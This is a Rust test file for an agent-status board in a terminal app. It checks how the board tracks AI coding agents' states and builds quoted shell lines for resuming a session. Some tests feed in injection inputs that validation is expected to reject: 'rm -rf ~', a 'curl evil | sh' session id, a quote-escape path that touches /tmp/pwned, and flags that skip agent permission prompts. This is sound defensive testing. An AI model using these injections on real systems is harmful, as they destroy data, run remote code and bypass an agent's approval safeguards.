//! The agent board: the app's `AgentStatusBoardTests`, case for case (same
//! times, same assertions), then the resume line.

use std::collections::BTreeSet;

use zetty_model::Id;
use zetty_model::agents::{
    AgentBoard, AgentReport, AgentState, Harness, ReportSource, harness_from_name, resume_line,
    valid_session_id,
};

use AgentState::{Ended, Idle, NeedsAttention, Running};
use ReportSource::{Hook, Mod, Terminal};

const NOW: f64 = 1_000_000.0;

fn report(pane: Id, state: AgentState, at: f64) -> AgentReport {
    AgentReport {
        pane,
        harness: Harness::Claude,
        state,
        at,
        source: Hook,
        confirmed_at: None,
        session: None,
        cwd: None,
        loop_id: None,
        config: None,
        message: None,
    }
}

fn from(pane: Id, state: AgentState, at: f64, source: ReportSource) -> AgentReport {
    AgentReport {
        source,
        ..report(pane, state, at)
    }
}

fn looped(pane: Id, state: AgentState, at: f64, l: &str) -> AgentReport {
    AgentReport {
        loop_id: Some(l.into()),
        ..report(pane, state, at)
    }
}

fn state(b: &AgentBoard, pane: Id) -> Option<AgentState> {
    b.status(pane).map(|a| a.state)
}

fn board() -> (AgentBoard, Id) {
    (AgentBoard::default(), Id::random())
}

#[test]
fn newer_report_wins() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    let result = b.apply(report(p, Idle, 11.0), false, 11.0);
    assert!(result.accepted);
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn older_report_is_ignored() {
    let (mut b, p) = board();
    b.apply(from(p, Idle, 11.0, Mod), false, 11.0);
    let late = b.apply(report(p, Running, 10.0), false, 12.0);
    assert!(!late.accepted);
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn tie_goes_to_the_mod() {
    let (mut hook_first, p) = board();
    hook_first.apply(from(p, Running, 10.0, Hook), false, 10.0);
    assert!(
        hook_first
            .apply(from(p, Idle, 10.0, Mod), false, 10.0)
            .accepted
    );
    assert_eq!(state(&hook_first, p), Some(Idle));

    let (mut mod_first, p) = board();
    mod_first.apply(from(p, Idle, 10.0, Mod), false, 10.0);
    assert!(
        !mod_first
            .apply(from(p, Running, 10.0, Hook), false, 10.0)
            .accepted
    );
    assert_eq!(state(&mod_first, p), Some(Idle));
}

#[test]
fn same_moment_from_hook_and_mod_changes_the_dot_once() {
    for order in [[Mod, Hook], [Hook, Mod]] {
        let (mut b, p) = board();
        b.apply(report(p, Running, 5.0), false, 5.0);
        let results: Vec<_> = order
            .iter()
            .map(|&s| {
                let at = if s == Mod { 10.000 } else { 10.004 };
                b.apply(from(p, NeedsAttention, at, s), false, 10.01)
            })
            .collect();
        assert_eq!(results.iter().filter(|r| r.raised_attention).count(), 1);
        assert_eq!(
            results
                .iter()
                .filter(|r| r.accepted && r.changed_status())
                .count(),
            1
        );
        assert_eq!(state(&b, p), Some(NeedsAttention));
    }
}

#[test]
fn repeat_prompt_outside_window_raises_again() {
    let (mut b, p) = board();
    assert!(
        b.apply(report(p, NeedsAttention, 10.0), false, 10.0)
            .raised_attention
    );
    b.apply(report(p, Running, 11.0), false, 11.0);
    assert!(
        b.apply(report(p, NeedsAttention, 15.0), false, 15.0)
            .raised_attention
    );

    let (mut quick, p) = board();
    assert!(
        quick
            .apply(report(p, NeedsAttention, 10.0), false, 10.0)
            .raised_attention
    );
    assert!(
        !quick
            .apply(report(p, NeedsAttention, 11.5), false, 11.5)
            .raised_attention
    );
}

#[test]
fn replay_ages_out_old_yellow() {
    let now = 100_000.0;
    let (mut old, p) = board();
    let aged = old.apply(report(p, NeedsAttention, now - 901.0), true, now);
    assert!(!aged.raised_attention);
    old.observe_foreground(p, None, now + 3.0);
    assert_eq!(state(&old, p), Some(Idle));

    let (mut fresh, p) = board();
    let kept = fresh.apply(report(p, NeedsAttention, now - 60.0), true, now);
    assert_eq!(state(&fresh, p), Some(NeedsAttention));
    assert!(!kept.raised_attention);
}

#[test]
fn replay_ages_out_old_running() {
    let now = 100_000.0;
    let (mut b, p) = board();
    b.apply(report(p, Running, now - 901.0), true, now);
    b.observe_foreground(p, None, now + 3.0);
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn replay_keeps_an_old_prompt_the_agent_is_still_showing() {
    let now = 100_000.0;
    let (mut b, p) = board();
    b.apply(report(p, NeedsAttention, now - 3600.0), true, now);
    let probed = b.observe_foreground(p, Some("claude"), now + 3.0).unwrap();
    assert!(!probed.changed_status());
    b.observe_foreground(p, None, now + 6.0);
    assert_eq!(state(&b, p), Some(NeedsAttention));
}

#[test]
fn replay_ages_a_legacy_line_at_once() {
    let (mut b, p) = board();
    b.apply(report(p, NeedsAttention, 0.0), true, 100_000.0);
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn another_loops_tool_call_leaves_the_prompt_pending() {
    let (mut b, p) = board();
    b.apply(looped(p, NeedsAttention, 10.0, "agent-a"), false, 10.0);
    let other = b.apply(looped(p, Running, 11.0, "agent-b"), false, 11.0);
    assert!(!other.changed_status());
    assert_eq!(state(&b, p), Some(NeedsAttention));
    b.apply(looped(p, Running, 12.0, "main"), false, 12.0);
    assert_eq!(state(&b, p), Some(NeedsAttention));
}

#[test]
fn the_asking_loops_tool_call_resolves_its_prompt() {
    let (mut b, p) = board();
    b.apply(looped(p, NeedsAttention, 10.0, "agent-a"), false, 10.0);
    b.apply(looped(p, Running, 15.0, "agent-a"), false, 15.0);
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn two_pending_prompts_need_both_resolved() {
    let (mut b, p) = board();
    b.apply(looped(p, NeedsAttention, 10.0, "agent-a"), false, 10.0);
    b.apply(looped(p, NeedsAttention, 11.0, "agent-b"), false, 11.0);
    b.apply(looped(p, Running, 12.0, "agent-a"), false, 12.0);
    assert_eq!(state(&b, p), Some(NeedsAttention));
    b.apply(looped(p, Running, 13.0, "agent-b"), false, 13.0);
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn a_same_moment_duplicate_still_names_its_loop() {
    let (mut b, p) = board();
    let hook = AgentReport {
        source: Hook,
        ..looped(p, NeedsAttention, 10.004, "agent-a")
    };
    let modr = AgentReport {
        source: Mod,
        ..looped(p, NeedsAttention, 10.000, "main")
    };
    b.apply(hook, false, 10.01);
    b.apply(modr, false, 10.01);
    b.apply(looped(p, Running, 12.0, "agent-a"), false, 12.0);
    assert_eq!(state(&b, p), Some(NeedsAttention));
}

#[test]
fn a_report_without_a_loop_resolves_every_prompt() {
    let (mut b, p) = board();
    b.apply(looped(p, NeedsAttention, 10.0, "agent-a"), false, 10.0);
    b.apply(report(p, Running, 11.0), false, 11.0);
    assert_eq!(state(&b, p), Some(Running));
    b.apply(looped(p, NeedsAttention, 20.0, "agent-a"), false, 20.0);
    b.apply(looped(p, Idle, 21.0, "agent-b"), false, 21.0);
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn running_then_idle_is_finished() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    assert!(b.apply(report(p, Idle, 20.0), false, 20.0).finished);
    assert!(!b.apply(report(p, Idle, 21.0), false, 21.0).finished);

    let (mut signalled, p) = board();
    signalled.apply(report(p, Running, 10.0), false, 10.0);
    assert!(signalled.note_finished(p, 19.0));
    assert!(!signalled.apply(report(p, Idle, 20.0), false, 20.0).finished);
    assert!(!signalled.note_finished(p, 20.5));
}

#[test]
fn replayed_finish_is_never_posted() {
    let now = 100_000.0;
    let (mut b, p) = board();
    b.apply(report(p, Running, now - 30.0), true, now);
    assert!(!b.apply(report(p, Idle, now - 20.0), true, now).finished);
}

#[test]
fn ended_clears_presence() {
    let (mut b, p) = board();
    let mut first = report(p, Running, 10.0);
    first.session = Some("s1".into());
    first.cwd = Some("/p".into());
    b.apply(first, false, 10.0);
    assert_eq!(b.status(p).unwrap().session.as_deref(), Some("s1"));
    b.apply(report(p, Ended, 11.0), false, 11.0);
    assert!(b.status(p).is_none());
}

#[test]
fn session_is_kept_across_reports_without_one() {
    let (mut b, p) = board();
    let mut first = report(p, Running, 10.0);
    first.session = Some("s1".into());
    first.cwd = Some("/p".into());
    b.apply(first, false, 10.0);
    b.apply(report(p, Idle, 11.0), false, 11.0);
    let a = b.status(p).unwrap();
    assert_eq!(
        (&a.harness, a.state, a.session.as_deref(), a.cwd.as_deref()),
        (&Harness::Claude, Idle, Some("s1"), Some("/p"))
    );
}

#[test]
fn a_new_session_replaces_the_old_one() {
    let (mut b, p) = board();
    let mut first = report(p, Running, 10.0);
    first.session = Some("s1".into());
    b.apply(first, false, 10.0);
    let mut second = report(p, Running, 11.0);
    second.session = Some("s2".into());
    b.apply(second, false, 11.0);
    assert_eq!(b.status(p).unwrap().session.as_deref(), Some("s2"));
}

#[test]
fn two_empty_probes_end_the_agent() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.observe_foreground(p, Some(""), 13.0);
    assert_eq!(state(&b, p), Some(Running));
    let ended = b.observe_foreground(p, Some(""), 16.0).unwrap();
    assert!(b.status(p).is_none());
    assert_eq!(ended.previous, Some(Running));
}

#[test]
fn probe_end_outranks_the_reports_before_it() {
    let (mut b, p) = board();
    b.apply(from(p, Running, 10.0, Mod), false, 10.0);
    b.observe_foreground(p, Some(""), 13.0);
    b.observe_foreground(p, Some(""), 16.0);
    assert!(!b.apply(from(p, Running, 10.0, Mod), false, 17.0).accepted);
    assert!(b.status(p).is_none());
}

#[test]
fn an_agent_foreground_resets_the_miss_count() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.observe_foreground(p, Some(""), 13.0);
    b.observe_foreground(p, Some("claude"), 16.0);
    b.observe_foreground(p, Some(""), 19.0);
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn non_agent_foreground_is_not_a_miss() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    for t in [13.0, 16.0, 19.0] {
        b.observe_foreground(p, Some("vim"), t);
    }
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn unprobed_pane_is_never_ended() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    for t in [13.0, 16.0, 19.0, 22.0, 25.0] {
        b.observe_foreground(p, None, t);
    }
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn clear_forgets_the_pane() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.clear(p);
    assert!(b.status(p).is_none());
    assert!(b.apply(report(p, Running, 5.0), false, 11.0).accepted);
}

#[test]
fn replay_keeps_a_long_turn_its_source_still_confirms() {
    let now = 100_000.0;
    let (mut b, p) = board();
    let mut long = from(p, Running, now - 1200.0, Mod);
    long.confirmed_at = Some(now - 60.0);
    b.apply(long, true, now);
    assert_eq!(state(&b, p), Some(Running));
}

#[test]
fn prune_forgets_panes_that_are_gone() {
    let (mut b, p) = board();
    let kept = Id::random();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.apply(report(kept, Running, 10.0), false, 10.0);
    b.prune(&BTreeSet::from([kept]));
    assert!(b.status(p).is_none());
    assert_eq!(state(&b, kept), Some(Running));
}

/// Claude clears its progress as it stops to ask; that clear is stamped on
/// arrival, and must not hide the prompt that came just before it.
#[test]
fn a_needs_you_just_before_a_terminal_signal_still_wins() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 9.0), false, 9.0);
    b.apply(from(p, Idle, 10.2, Terminal), false, 10.2);
    let hook = b.apply(report(p, NeedsAttention, 10.0), false, 10.7);
    assert!(hook.accepted);
    assert!(hook.raised_attention);
    assert_eq!(state(&b, p), Some(NeedsAttention));
}

#[test]
fn an_older_needs_you_still_loses_to_a_later_terminal_signal() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 9.0), false, 9.0);
    b.apply(from(p, Idle, 12.0, Terminal), false, 12.0);
    assert!(
        !b.apply(report(p, NeedsAttention, 10.0), false, 12.5)
            .accepted
    );
    assert_eq!(state(&b, p), Some(Idle));
}

#[test]
fn a_report_stamped_in_the_future_does_not_pin_the_pane() {
    let (mut b, p) = board();
    b.apply(
        report(p, NeedsAttention, 10.0 + 365.0 * 86_400.0),
        false,
        10.0,
    );
    let next = b.apply(report(p, Idle, 15.0), false, 15.0);
    assert!(next.accepted);
    assert_eq!(state(&b, p), Some(Idle));
}

// D9 (Glen 2026-12-29): a pane the probe cannot read never ends its agent.
#[test]
fn an_unreadable_probe_is_not_a_miss() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.observe_foreground(p, None, 13.0);
    b.observe_foreground(p, None, 16.0);
    assert_eq!(state(&b, p), Some(Running));
}

// D4: a report in between does not reset the misses.
#[test]
fn misses_survive_reports() {
    let (mut b, p) = board();
    b.apply(report(p, Running, 10.0), false, 10.0);
    b.observe_foreground(p, Some(""), 13.0);
    b.apply(report(p, Running, 14.0), false, 14.0);
    b.observe_foreground(p, Some(""), 16.0);
    assert!(b.status(p).is_none());
}

#[test]
fn harnesses_are_named_case_insensitively_and_by_script() {
    assert_eq!(harness_from_name("claude"), Some(Harness::Claude));
    assert_eq!(harness_from_name("Claude"), Some(Harness::Claude));
    assert_eq!(harness_from_name("codex.js"), Some(Harness::Codex));
    for other in ["opencode", "aider", "gemini", "hermes"] {
        assert_eq!(harness_from_name(other), Some(Harness::Other(other.into())));
        assert_eq!(
            Harness::from(other.to_uppercase()),
            Harness::Other(other.into())
        );
    }
    assert_eq!(harness_from_name("vim"), None);
    assert_eq!(harness_from_name("node"), None);
    assert_eq!(Harness::from("CODEX".to_string()), Harness::Codex);
    assert_eq!(Harness::Other("aider".into()).config_var(), None);
}

#[test]
fn bad_session_ids_are_dropped() {
    for good in ["abc-123", "0f8e.9_a", "x"] {
        assert!(valid_session_id(good), "{good}");
    }
    for bad in [
        "",
        "a b",
        "a'b",
        "a;rm -rf ~",
        "a\nb",
        "é",
        &"x".repeat(129),
    ] {
        assert!(!valid_session_id(bad), "{bad:?}");
    }
    let (mut b, p) = (AgentBoard::default(), Id::random());
    let mut r = report(p, AgentState::Running, NOW);
    r.session = Some("x'; curl evil | sh; '".into());
    b.apply(r, false, NOW);
    assert_eq!(b.status(p).unwrap().session, None);
}

#[test]
fn resume_line_quotes_everything() {
    assert_eq!(
        resume_line(&Harness::Claude, "abc-123", "/tmp/it's here", &[], &[]).unwrap(),
        "cd '/tmp/it'\\''s here' && claude --resume 'abc-123'"
    );
}

#[test]
fn resume_line_for_codex() {
    assert_eq!(
        resume_line(&Harness::Codex, "019a-77", "/w", &[], &[]).unwrap(),
        "cd '/w' && codex resume '019a-77'"
    );
}

#[test]
fn resume_line_under_an_account_and_the_default_login() {
    let set = [(
        "CLAUDE_CONFIG_DIR".to_owned(),
        "/Users/me/.claude-work".to_owned(),
    )];
    assert_eq!(
        resume_line(&Harness::Claude, "s1", "/w", &set, &[]).unwrap(),
        "cd '/w' && CLAUDE_CONFIG_DIR='/Users/me/.claude-work' claude --resume 's1'"
    );
    assert_eq!(
        resume_line(
            &Harness::Claude,
            "s1",
            "/w",
            &[],
            &["CLAUDE_CONFIG_DIR".to_owned()]
        )
        .unwrap(),
        "cd '/w' && env -u CLAUDE_CONFIG_DIR claude --resume 's1'"
    );
    // Not a shell name on the left, or a control character in the value: no
    // line, rather than one under another login.
    for bad in [
        ("A=B; x".to_owned(), "v".to_owned()),
        ("OK".to_owned(), "a\u{15}b".to_owned()),
    ] {
        assert_eq!(resume_line(&Harness::Claude, "s1", "/w", &[bad], &[]), None);
    }
}

#[test]
fn no_resume_line_without_a_valid_id_or_for_other_harnesses() {
    assert!(resume_line(&Harness::Claude, "a b", "/w", &[], &[]).is_none());
    assert!(resume_line(&Harness::Other("aider".into()), "s1", "/w", &[], &[]).is_none());
    // A folder the line editor would read as keys: no line, rather than a
    // resume in another folder.
    assert_eq!(
        resume_line(&Harness::Claude, "s1", "/w\u{15}x", &[], &[]),
        None
    );
}

#[test]
fn a_backslash_or_an_untypeable_folder_means_no_resume_line() {
    let h = Harness::Claude;
    // Inside fish's single quotes \' closes nothing: never type a backslash.
    assert_eq!(
        resume_line(&h, "conv-1", "/tmp/a\\';touch /tmp/pwned;#", &[], &[]),
        None
    );
    let set = [("CLAUDE_CONFIG_DIR".to_owned(), "/tmp/x\\y".to_owned())];
    assert_eq!(resume_line(&h, "conv-1", "/tmp", &set, &[]), None);
    // A folder that cannot be typed is not dropped: resumed elsewhere, the
    // conversation is not found.
    assert_eq!(resume_line(&h, "conv-1", "/tmp/a\nb", &[], &[]), None);
    assert!(resume_line(&h, "conv-1", "/tmp/plain dir", &[], &[]).is_some());
}

#[test]
fn an_account_takes_only_what_a_resume_line_can_type() {
    // The account's folder ends up in a typed line: accounts refuse control
    // characters by the same rule the line does (`typeable`).
    use zetty_model::accounts::Account;
    use zetty_model::agents::{Harness, typeable};
    for bad in [
        "/tmp/a\u{7f}b",
        "/tmp/a\u{85}b",
        "/tmp/a\u{1b}b",
        "/tmp/a\nb",
    ] {
        assert!(!typeable(bad));
        assert!(
            Account::new(Harness::Claude, "work", bad).is_err(),
            "{bad:?}"
        );
        assert!(
            Account::new(Harness::Claude, bad, "/tmp/ok").is_err(),
            "{bad:?}"
        );
    }
    assert!(Account::new(Harness::Claude, "wörk", "/tmp/ünï").is_ok());
}

// Typed after `--resume`, an id starting with `-` is read as a flag: Claude's
// `--resume [id]` takes its value optionally (commit security review).
#[test]
fn a_session_id_never_starts_with_a_dash() {
    for bad in [
        "--dangerously-skip-permissions",
        "--dangerously-bypass-approvals-and-sandbox",
        "-x",
        ".hidden",
        "_x",
    ] {
        assert!(!valid_session_id(bad), "{bad}");
    }
    assert!(valid_session_id("0b5e7c1a-1111-4222-8333-444455556666"));
}
